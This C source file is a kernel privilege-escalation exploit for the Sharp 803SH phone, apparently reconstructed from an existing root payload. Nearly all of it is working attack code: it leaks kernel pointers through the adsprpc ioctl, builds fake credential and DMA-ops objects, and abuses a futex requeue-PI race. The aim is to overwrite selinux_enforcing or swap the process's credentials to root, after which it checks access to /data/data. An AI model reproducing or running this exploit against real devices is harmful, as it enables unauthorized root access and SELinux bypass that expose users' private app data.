/*
 * Sharp 803SH (SG803SH) kernel privilege escalation payload, reconstructed
 * from the Hotaru803 root payload.
 *
 * The parent passes a struct root_job with real runtime addresses:
 *   ROOT_MODE_ZERO_WRITE - single zero/pointer write (used to clear
 *                           selinux_enforcing)
 *   ROOT_MODE_ESCALATE   - full two-trigger credential escalation
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netinet/in.h>
#include <pthread.h>
#include <signal.h>
#include <stddef.h>
#include <stdint.h>
#include <stdarg.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <time.h>
#include <unistd.h>

#include "payloads.h"

#define OUT_PATH "/data/local/tmp/root.out"

#define FRPC_IOCTL_INVOKE 0xc0105201u
#define FRPC_IOCTL_PERF   0xc0185209u
#define FRPC_IOCTL_MUNMAP 0xc018520du

#define FUTEX_LOCK_PI 6
#define FUTEX_WAIT_REQUEUE_PI 11
#define FUTEX_CMP_REQUEUE_PI 12

#define FAKE_MAP_FD 0x1234
#define SOCKET_BUFFER_BYTES 0x2000
#define WAIT_SENDMMSG_MS 3000
#define FULL_CAPS 0x3fffffffffULL

struct frpc_invoke {
    uint32_t handle;
    uint32_t sc;
    void *pra;
};

struct frpc_perf {
    void *data;
    uint32_t numkeys;
    uint32_t pad;
    void *keys;
};

struct perf_data {
    int64_t count;
    int64_t flush;
    int64_t map;
    int64_t copy;
    int64_t link;
    int64_t getargs;
    int64_t putargs;
    int64_t invargs;
    int64_t invoke;
    int64_t tid;
    void *hn_next;
    void *hn_pprev;
};

struct munmap_fd {
    uint32_t fd;
    uint32_t pad;
    uint64_t va;
    uint64_t len;
};

struct raw_msghdr {
    void *msg_name;
    uint32_t msg_namelen;
    uint32_t __pad1;
    void *msg_iov;
    uint64_t msg_iovlen;
    void *msg_control;
    uint64_t msg_controllen;
    uint32_t msg_flags;
    uint32_t __pad2;
};

struct raw_mmsghdr {
    struct raw_msghdr msg_hdr;
    uint32_t msg_len;
    uint32_t __pad;
};

/* Recovered kernel object overlays used by the futex write primitive. */
struct fake_cred {
    uint32_t usage;             /* 0x00 */
    uint32_t uid;               /* 0x04 */
    uint32_t gid;               /* 0x08 */
    uint32_t suid;              /* 0x0c */
    uint32_t sgid;              /* 0x10 */
    uint32_t euid;              /* 0x14 */
    uint32_t egid;              /* 0x18 */
    uint32_t fsuid;             /* 0x1c */
    uint32_t fsgid;             /* 0x20 */
    uint32_t securebits;        /* 0x24 */
    uint64_t cap_inheritable;   /* 0x28 */
    uint64_t cap_permitted;     /* 0x30 */
    uint64_t cap_effective;     /* 0x38 */
    uint64_t cap_bset;          /* 0x40 */
    uint64_t cap_ambient;       /* 0x48 */
    uint8_t jit_keyring;        /* 0x50 */
    uint8_t pad_51[7];
    void *session_keyring;      /* 0x58 */
    void *process_keyring;      /* 0x60 */
    void *thread_keyring;       /* 0x68 */
    void *request_key_auth;     /* 0x70 */
    void *security;             /* 0x78 */
    void *user;                 /* 0x80 */
    void *user_ns;              /* 0x88 */
    void *group_info;           /* 0x90 */
    void *rcu_next;             /* 0x98 */
    void *rcu_func;             /* 0xa0 */
};

/* A1 is simultaneously a fake cred, fake rt_mutex/waiter layout, fake
 * dma_map_ops, and fake device archdata. */
struct fake_dma_map_ops {
    void *alloc;                /* +0x00 -> A1+0x1a0 */
    void *free;                 /* +0x08 -> A1+0x1a8 */
    void *map_page;             /* +0x10 */
    void *unmap_page;           /* +0x18 */
    void *map_sg;               /* +0x20 */
    void *unmap_sg;             /* +0x28 */
    void *map_resource;         /* +0x30 */
    void *unmap_resource;       /* +0x38 */
    void *alloc_noncoherent;    /* +0x40 */
    void *free_noncoherent;     /* +0x48 */
    void *mmap;                 /* +0x50 */
    void *get_sgtable;          /* +0x58 */
    void *map_page_attrs;       /* +0x60 */
    void *unmap_page_attrs;     /* +0x68 */
    void *map_sg_attrs;         /* +0x70 */
    void *unmap_sg_attrs;       /* +0x78 */
};

struct fake_dev_archdata {
    void *dma_mem;              /* +0x00 -> A1+0x220 */
    void *reserved_08;          /* +0x08 */
    void *reserved_10;          /* +0x10 */
    struct fake_dma_map_ops *dma_ops; /* +0x18 -> A1+0x238 */
};

struct fake_dma_mem {
    uint64_t size;              /* +0x00 -> A1+0x240 */
    uint64_t reserved_08;       /* +0x08 */
    uint64_t reserved_10;       /* +0x10 */
    uint64_t length;            /* +0x18 -> A1+0x258 */
    void *target;               /* +0x20 -> A1+0x260 */
    uint32_t flags;             /* +0x28 -> A1+0x268 */
    uint32_t pad_2c;            /* +0x2c */
};

/* A1 is simultaneously a fake cred, fake rt_mutex/waiter layout, fake
 * dma_map_ops, and fake device archdata. */
struct fake_a1 {
    struct fake_cred cred;      /* 0x000 */
    uint8_t pad_0a8[0x28];      /* 0x0a8..0x0cf */
    void *priv_data;            /* 0x0d0 */
    uint8_t pad_0d8[0x14];      /* 0x0d8..0x0eb */
    uint32_t leftmost_tag;      /* 0x0ec */
    struct fake_lock lock;      /* 0x0f0..0x133 */
    uint8_t pad_134[0x4c];      /* 0x134..0x17f */
    uint32_t security_blob;     /* 0x180 */
    uint32_t device_ref;        /* 0x184 */
    uint8_t pad_188[0x18];      /* 0x188..0x19f */
    struct fake_dma_map_ops dma_ops;   /* 0x1a0..0x21f */
    struct fake_dev_archdata archdata; /* 0x220..0x23f */
    struct fake_dma_mem dma_mem;       /* 0x240..0x26f */
    uint8_t pad_270[0x10];      /* 0x270..0x27f */
};

/* A2 is a fake fastrpc_mmap with the same fake rt_mutex/waiter layout. */
struct fake_a2 {
    struct {
        void *next;             /* 0x00 */
        void *pprev;            /* 0x08 */
    } hlist;
    void *fl;                   /* 0x10 */
    uint64_t pad_18;            /* 0x18 */
    int32_t fd;                 /* 0x20 */
    uint32_t flags;             /* 0x24 */
    uint8_t pad_28[0x18];       /* 0x28..0x3f */
    uint64_t reserved_40;       /* 0x40 */
    uint64_t phys;              /* 0x48 */
    uint64_t size;              /* 0x50 */
    uint64_t va;                /* 0x58 */
    uint64_t len;               /* 0x60 */
    uint32_t refs;              /* 0x68 */
    uint32_t pad_6c;            /* 0x6c */
    uint8_t pad_70[0x08];       /* 0x70..0x77 */
    uint64_t hlist_sink;        /* 0x78 */
    uint8_t pad_80[0x6c];       /* 0x80..0xeb */
    uint32_t leftmost_tag;      /* 0xec */
    struct fake_lock lock;      /* 0xf0..0x133 */
    uint8_t pad_134[0x14c];     /* 0x134..0x27f */
};

_Static_assert(sizeof(struct fake_cred) == 0xa8, "fake_cred size");
_Static_assert(offsetof(struct fake_cred, security) == 0x78, "cred.security");
_Static_assert(offsetof(struct fake_cred, user) == 0x80, "cred.user");
_Static_assert(offsetof(struct fake_cred, user_ns) == 0x88, "cred.user_ns");
_Static_assert(offsetof(struct fake_cred, group_info) == 0x90, "cred.group_info");
_Static_assert(sizeof(struct fake_dma_map_ops) == 0x80, "fake_dma_map_ops size");
_Static_assert(sizeof(struct fake_dev_archdata) == 0x20, "fake_dev_archdata size");
_Static_assert(sizeof(struct fake_dma_mem) == 0x30, "fake_dma_mem size");
_Static_assert(sizeof(struct fake_a1) == 0x280, "fake_a1 size");
_Static_assert(offsetof(struct fake_a1, priv_data) == 0xd0, "A1.priv_data");
_Static_assert(offsetof(struct fake_a1, leftmost_tag) == 0xec, "A1.leftmost_tag");
_Static_assert(offsetof(struct fake_a1, lock) == 0xf0, "A1.lock");
_Static_assert(offsetof(struct fake_a1, security_blob) == 0x180, "A1.security_blob");
_Static_assert(offsetof(struct fake_a1, device_ref) == 0x184, "A1.device_ref");
_Static_assert(offsetof(struct fake_a1, dma_ops) == 0x1a0, "A1.dma_ops");
_Static_assert(offsetof(struct fake_a1, archdata) == 0x220, "A1.archdata");
_Static_assert(offsetof(struct fake_a1, dma_mem) == 0x240, "A1.dma_mem");
_Static_assert(sizeof(struct fake_a2) == 0x280, "fake_a2 size");
_Static_assert(offsetof(struct fake_a2, fd) == 0x20, "A2.fd");
_Static_assert(offsetof(struct fake_a2, flags) == 0x24, "A2.flags");
_Static_assert(offsetof(struct fake_a2, phys) == 0x48, "A2.phys");
_Static_assert(offsetof(struct fake_a2, size) == 0x50, "A2.size");
_Static_assert(offsetof(struct fake_a2, va) == 0x58, "A2.va");
_Static_assert(offsetof(struct fake_a2, len) == 0x60, "A2.len");
_Static_assert(offsetof(struct fake_a2, refs) == 0x68, "A2.refs");
_Static_assert(offsetof(struct fake_a2, hlist_sink) == 0x78, "A2.hlist_sink");
_Static_assert(offsetof(struct fake_a2, lock) == 0xf0, "A2.lock");

static FILE *g_out;

__attribute__((weak)) void root_success_hook(void) {
}

static const struct root_job *g_job;
static uint64_t g_write_value;
static uint64_t g_zero_write_target;
static int g_phys_zero;

static struct fake_a1 pA1;
static struct fake_a2 pA2;

static struct trigger_addr trig;
static volatile uint32_t *f_wait;
static volatile uint32_t *f_pi_target;
static volatile uint32_t *f_pi_chain;
static volatile uint32_t *f_l2;

static volatile int waiter_ready;
static volatile int waiter_waiting;
static volatile int owner_started;
static volatile int in_sendmmsg;

static int sp[2] = {-1, -1};

static void rep(const char *fmt, ...) {
    va_list ap, ap2;
    va_start(ap, fmt);
    va_copy(ap2, ap);
    vprintf(fmt, ap);
    if (g_out) {
        vfprintf(g_out, fmt, ap2);
        fflush(g_out);
        fsync(fileno(g_out));
    }
    va_end(ap2);
    va_end(ap);
    fflush(stdout);
}

static void onsig(int sig) {
    (void)sig;
    _exit(42);
}

static uint64_t leak_fl(int *out_fd) {
    int fd = open("/dev/adsprpc-smd", O_RDONLY);
    if (fd < 0)
        return 0;

    struct frpc_invoke inv;
    memset(&inv, 0, sizeof(inv));
    inv.handle = 0x5000;
    ioctl(fd, FRPC_IOCTL_INVOKE, &inv);

    struct perf_data pd;
    memset(&pd, 0xCC, sizeof(pd));
    struct frpc_perf perf;
    memset(&perf, 0, sizeof(perf));
    perf.data = &pd;
    if (ioctl(fd, FRPC_IOCTL_PERF, &perf) == 0) {
        uint64_t p = (uint64_t)pd.hn_pprev;
        if (p > 0xfffffeffffffffffULL) {
            *out_fd = fd;
            return p - 0x90;
        }
    }
    close(fd);
    return 0;
}

static void *waiter_thread(void *arg) {
    (void)arg;
    static char big[1 << 20];

    syscall(__NR_futex, f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    __sync_synchronize();
    waiter_ready = 1;
    while (!owner_started)
        usleep(500);
    struct timespec to;
    clock_gettime(CLOCK_MONOTONIC, &to);
    to.tv_sec += 1;
    __sync_synchronize();
    waiter_waiting = 1;
    syscall(__NR_futex, f_wait, FUTEX_WAIT_REQUEUE_PI, 0, &to, f_pi_target, 0);
    syscall(__NR_futex, f_l2, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    memset(big, 'A', sizeof(big));

    struct iovec iov;
    iov.iov_base = big;
    iov.iov_len = sizeof(big);
    struct raw_mmsghdr mm;
    memset(&mm, 0, sizeof(mm));
    mm.msg_hdr.msg_name = &trig;
    mm.msg_hdr.msg_namelen = sizeof(trig);
    mm.msg_hdr.msg_iov = &iov;
    mm.msg_hdr.msg_iovlen = 1;
    in_sendmmsg = 1;
    syscall(__NR_sendmmsg, sp[0], &mm, 1, 0);
    sleep(1);
    return NULL;
}

static void *owner_thread(void *arg) {
    (void)arg;
    syscall(__NR_futex, f_pi_target, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    while (!waiter_ready)
        usleep(500);
    __sync_synchronize();
    owner_started = 1;
    syscall(__NR_futex, f_pi_chain, FUTEX_LOCK_PI, 0, NULL, NULL, 0);
    sleep(6);
    return NULL;
}

static int do_trigger(uint64_t rb_parent, uint64_t rb_left, uint64_t lock_addr) {
    memset(&trig, 0, sizeof(trig));
    trig.family = 2;
    trig.rb_parent = rb_parent;
    trig.rb_left = rb_left;
    trig.node = g_job->addr.init_task;
    trig.lock = lock_addr;
    trig.prio = 139;

    int lfd = socket(AF_INET, SOCK_STREAM, 0);
    struct sockaddr_in sa;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_addr.s_addr = htonl(0x7f000001u);
    sa.sin_port = 0;
    if (bind(lfd, (struct sockaddr *)&sa, sizeof(sa)) < 0) {
        perror("bind");
        return 0;
    }
    listen(lfd, 1);
    socklen_t slen = sizeof(sa);
    getsockname(lfd, (struct sockaddr *)&sa, &slen);
    sp[0] = socket(AF_INET, SOCK_STREAM, 0);
    if (connect(sp[0], (struct sockaddr *)&sa, sizeof(sa)) < 0) {
        perror("connect");
        return 0;
    }
    sp[1] = accept(lfd, NULL, NULL);
    close(lfd);

    int optval = SOCKET_BUFFER_BYTES;
    setsockopt(sp[0], SOL_SOCKET, SO_SNDBUF, &optval, sizeof(optval));
    setsockopt(sp[1], SOL_SOCKET, SO_RCVBUF, &optval, sizeof(optval));
    int flags = fcntl(sp[0], F_GETFL);
    fcntl(sp[0], F_SETFL, flags | O_NONBLOCK);
    char fill[4096];
    memset(fill, 'F', sizeof(fill));
    while (write(sp[0], fill, sizeof(fill)) > 0) {
    }
    fcntl(sp[0], F_SETFL, flags);

    in_sendmmsg = 0;
    owner_started = 0;
    waiter_waiting = 0;
    waiter_ready = 0;

    f_wait = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                  MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (f_wait == MAP_FAILED) {
        perror("mmap");
        exit(1);
    }
    memset((void *)f_wait, 0, 4096);
    f_pi_target = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                       MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (f_pi_target == MAP_FAILED) {
        perror("mmap");
        exit(1);
    }
    memset((void *)f_pi_target, 0, 4096);
    f_pi_chain = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                      MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (f_pi_chain == MAP_FAILED) {
        perror("mmap");
        exit(1);
    }
    memset((void *)f_pi_chain, 0, 4096);
    f_l2 = mmap(NULL, 4096, PROT_READ | PROT_WRITE,
                MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (f_l2 == MAP_FAILED) {
        perror("mmap");
        exit(1);
    }
    memset((void *)f_l2, 0, 4096);

    pthread_t tw, to;
    pthread_create(&tw, NULL, waiter_thread, NULL);
    pthread_create(&to, NULL, owner_thread, NULL);
    while (!waiter_waiting || !owner_started)
        usleep(200);
    usleep(50000);

    long r = syscall(__NR_futex, f_wait, FUTEX_CMP_REQUEUE_PI, 1,
                     (void *)1, f_pi_target, 0);
    int re = r < 0 ? errno : 0;
    rep("    CMP_REQUEUE_PI=%ld errno=%d\n", r, re);
    sleep(2);

    if (!in_sendmmsg) {
        for (int i = 0; i < WAIT_SENDMMSG_MS && !in_sendmmsg; i++)
            usleep(1000);
    }
    if (in_sendmmsg) {
        usleep(60000);
        struct timespec ts;
        clock_gettime(CLOCK_MONOTONIC, &ts);
        ts.tv_sec += 2;
        r = syscall(__NR_futex, f_l2, FUTEX_LOCK_PI, 0, &ts, NULL, 0);
        int le = r < 0 ? errno : 0;
        rep("    LOCK_PI(L2)=%ld errno=%d  (survival means the chain completed)\n", r, le);
    } else {
        rep("[!] waiter thread did not enter sendmmsg within 3s; aborting this trigger\n");
        if (g_out) {
            fclose(g_out);
            g_out = NULL;
        }
    }
    return 0;
}

static void init_fake_lock(struct fake_lock *lock, uint64_t base) {
    lock->rb_parent_color = 1;
    lock->waiters_rb_node = (void *)(base + offsetof(struct fake_a2, lock));
    lock->waiters_leftmost = (void *)(base + offsetof(struct fake_a2, leftmost_tag));
    lock->waiter_lock = (void *)(base + offsetof(struct fake_a2, lock) +
                                 offsetof(struct fake_lock, wait_lock));
    lock->waiter_prio = 100;
}

/* Address of the wait_lock/futex word inside a fake object's fake_lock. */
static uint64_t lock_word(uint64_t base) {
    return base + offsetof(struct fake_a2, lock) + offsetof(struct fake_lock, wait_lock);
}

static void build_A1(uint64_t A1) {
    const uint64_t caps = FULL_CAPS;

    memset(&pA1, 0, sizeof(pA1));
    pA1.cred.usage = 4096;
    pA1.cred.cap_inheritable = caps;
    pA1.cred.cap_permitted = caps;
    pA1.cred.cap_effective = caps;
    pA1.cred.cap_bset = caps;
    pA1.cred.cap_ambient = caps;
    pA1.cred.security = (void *)(A1 + offsetof(struct fake_a1, security_blob));
    pA1.cred.user = (void *)g_job->addr.root_user;
    pA1.cred.user_ns = (void *)g_job->addr.init_user_ns;
    pA1.cred.group_info = (void *)g_job->addr.init_groups;

    init_fake_lock(&pA1.lock, A1);
    pA1.device_ref = 1;

    pA1.dma_ops.free = (void *)g_job->addr.override_creds;
    pA1.dma_ops.map_page = (void *)g_job->addr.override_creds;
    pA1.dma_ops.unmap_page = (void *)g_job->addr.override_creds;
    pA1.dma_ops.map_sg = (void *)g_job->addr.override_creds;
    pA1.dma_ops.unmap_sg = (void *)g_job->addr.override_creds;
    pA1.dma_ops.map_resource = (void *)g_job->addr.override_creds;
    pA1.dma_ops.unmap_resource = (void *)g_job->addr.override_creds;
    pA1.dma_ops.alloc_noncoherent = (void *)g_job->addr.override_creds;
    pA1.dma_ops.free_noncoherent = (void *)g_job->addr.override_creds;
    pA1.dma_ops.mmap = (void *)g_job->addr.override_creds;
    pA1.dma_ops.get_sgtable = (void *)g_job->addr.override_creds;
    pA1.dma_ops.map_page_attrs = (void *)g_job->addr.override_creds;
    pA1.dma_ops.unmap_page_attrs = (void *)g_job->addr.override_creds;
    pA1.dma_ops.map_sg_attrs = (void *)g_job->addr.override_creds;
    pA1.dma_ops.unmap_sg_attrs = (void *)g_job->addr.override_creds;

    pA1.archdata.dma_ops = (void *)(A1 + offsetof(struct fake_a1, dma_ops));
}

static void build_A2(uint64_t A2, uint64_t fl2, int refs) {
    memset(&pA2, 0, sizeof(pA2));
    pA2.hlist.pprev = (void *)(g_zero_write_target
                                    ? g_zero_write_target
                                    : A2 + offsetof(struct fake_a2, hlist_sink));
    pA2.fl = (void *)fl2;
    pA2.fd = FAKE_MAP_FD;
    pA2.flags = 4;
    pA2.phys = g_phys_zero ? 0 : 4096;
    pA2.size = 4096;
    pA2.va = 4096;
    pA2.len = 4096;
    pA2.refs = (uint32_t)refs;

    init_fake_lock(&pA2.lock, A2);
}

int root_payload_run(const struct root_job *job) {
    if (!job || (job->mode != ROOT_MODE_ZERO_WRITE &&
                 job->mode != ROOT_MODE_ESCALATE)) {
        fprintf(stderr, "root payload: invalid job\n");
        return 1;
    }
    g_job = job;
    signal(SIGPIPE, SIG_IGN);
    signal(SIGSEGV, onsig);
    signal(SIGBUS, onsig);
    signal(SIGABRT, onsig);
    g_out = fopen(OUT_PATH, "w");

    int is_zw = (job->mode == ROOT_MODE_ZERO_WRITE);
    int refs = 1;
    g_phys_zero = is_zw;
    g_zero_write_target = 0;
    g_write_value = 0;
    if (is_zw) {
        g_zero_write_target = job->write_target;
        g_write_value = job->write_value;
    }

    rep("Root payload: %s mode\n", is_zw ? "zero-write" : "escalate");
    rep("[*] gfa=%#llx commit_creds=%#llx override_creds=%#llx\n",
        (unsigned long long)job->addr.gfa,
        (unsigned long long)job->addr.commit_creds,
        (unsigned long long)job->addr.override_creds);


    int fd2 = -1;
    uint64_t fl2 = leak_fl(&fd2);
    if (!fl2) {
        rep("failed to leak fl2\n");
        goto fail;
    }
    rep("[1] fl2 = %#llx\n", (unsigned long long)fl2);

    int dg[2];
    if (socketpair(AF_UNIX, SOCK_DGRAM, 0, dg) != 0) {
        rep("socketpair failed\n");
        goto fail;
    }

    int f1 = -1;
    uint64_t A1 = leak_fl(&f1);
    if (!A1) {
        rep("failed to leak A1\n");
        goto fail;
    }
    build_A1(A1);
    close(f1);
    ssize_t n1 = send(dg[0], &pA1, sizeof(pA1), 0);
    int e1 = errno;

    int f2 = -1;
    uint64_t A2 = leak_fl(&f2);
    if (!A2 || A2 == A1) {
        rep("[!] placement failed: A2=%#llx (A1=%#llx)\n",
            (unsigned long long)A2, (unsigned long long)A1);
        if (g_out)
            fclose(g_out);
        return 2;
    }
    build_A2(A2, fl2, refs);
    close(f2);
    ssize_t n2 = send(dg[0], &pA2, sizeof(pA2), 0);
    int e2 = errno;

    rep("[*] fake objects: A1=%#llx A2=%#llx\n",
        (unsigned long long)A1, (unsigned long long)A2);
    if (n1 != (ssize_t)sizeof(pA1)) {
        rep("[!] sending A1 failed: %s\n", strerror(e1));
        goto fail;
    }
    if (n2 != (ssize_t)sizeof(pA2)) {
        rep("[!] sending A2 failed: %s\n", strerror(e2));
        goto fail;
    }

    int probe_fd = -1;
    uint64_t probe = leak_fl(&probe_fd);
    if (!probe) {
        rep("[!] placement probe failed\n");
        goto fail;
    }
    if (probe == A1 || probe == A2) {
        rep("[!] placement failed: the payload datagram did not occupy A1/A2\n");
        if (g_out)
            fclose(g_out);
        return 2;
    }
    rep("[*] placement verified\n");

    rep("[*] trigger 1: point fl2->maps.first at A2\n");
    fflush(stdout);
    do_trigger(fl2 + FRPC_MAPS_FIRST_OFFSET, A2, lock_word(A2));
    sleep(2);

    pid_t pid = fork();
    if (pid < 0) {
        rep("[!] fork failed: %s\n", strerror(errno));
        goto fail;
    }
    if (pid > 0) {
        rep("[*] process 0 resident (pid=%d), trigger 2 in pid=%d\n",
            (int)getpid(), (int)pid);
        fflush(stdout);
        for (;;)
            sleep(3600);
    }

    if (is_zw) {
        uint64_t target = g_zero_write_target;
        uint64_t node = target - 8;
        uint64_t val = g_write_value;
        rep("[*] trigger 2: write %#llx to %#llx\n",
            (unsigned long long)val, (unsigned long long)target);
        fflush(stdout);
        do_trigger(node, val, lock_word(A1));
        sleep(2);
        rep("[+] zero-write complete\n");
        fflush(stdout);
        if (g_out)
            fclose(g_out);
        return 0;
    }

    rep("[*] trigger 2: point gfa.dev at the fake cred (A1)\n");
    fflush(stdout);
    do_trigger(g_job->addr.gfa + GFA_DEV_OFFSET, A1, lock_word(A1));
    sleep(2);

    rep("[*] invoking dma_free_attrs through MUNMAP_FD\n");
    fflush(stdout);
    struct munmap_fd m;
    memset(&m, 0, sizeof(m));
    m.fd = FAKE_MAP_FD;
    m.va = 4096;
    m.len = 256;
    errno = 0;
    long mret = ioctl(fd2, FRPC_IOCTL_MUNMAP, &m);
    int merr = errno;
    rep("[*] MUNMAP_FD -> %ld (errno=%d)\n", mret, merr);

    uid_t uid = getuid();
    uid_t euid = geteuid();
    gid_t gid = getgid();
    rep("[*] uid=%d euid=%d gid=%d\n", (int)uid, (int)euid, (int)gid);
    fflush(stdout);

    if (euid != 0) {
        rep("[!] credential swap did not happen\n");
        if (g_out)
            fclose(g_out);
        return 1;
    }

    rep("[+] euid=0\n");
    int fd = open("/data/data", O_RDONLY | O_DIRECTORY);
    if (fd < 0) {
        rep("[!] open(/data/data) failed: %s\n", strerror(errno));
    } else {
        rep("[+] open(/data/data) succeeded\n");
        close(fd);
    }
    rep("ROOT_READY\n");
    fflush(stdout);
    if (g_out) {
        fclose(g_out);
        g_out = NULL;
    }
    root_success_hook();
    for (;;)
        sleep(3600);

fail:
    if (g_out)
        fclose(g_out);
    return 1;
}
